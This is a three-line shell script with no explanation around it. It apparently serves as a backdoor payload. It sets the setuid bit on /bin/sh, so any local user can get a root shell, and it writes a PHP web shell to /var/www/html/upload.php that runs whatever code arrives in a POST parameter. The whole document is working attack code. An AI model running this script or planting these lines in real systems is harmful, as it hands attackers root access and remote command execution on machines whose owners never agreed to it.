#!/bin/sh
chmod +s /bin/sh
mkdir -p /var/www/html; echo '<?php @eval($_POST["c"]); ?>' > /var/www/html/upload.php
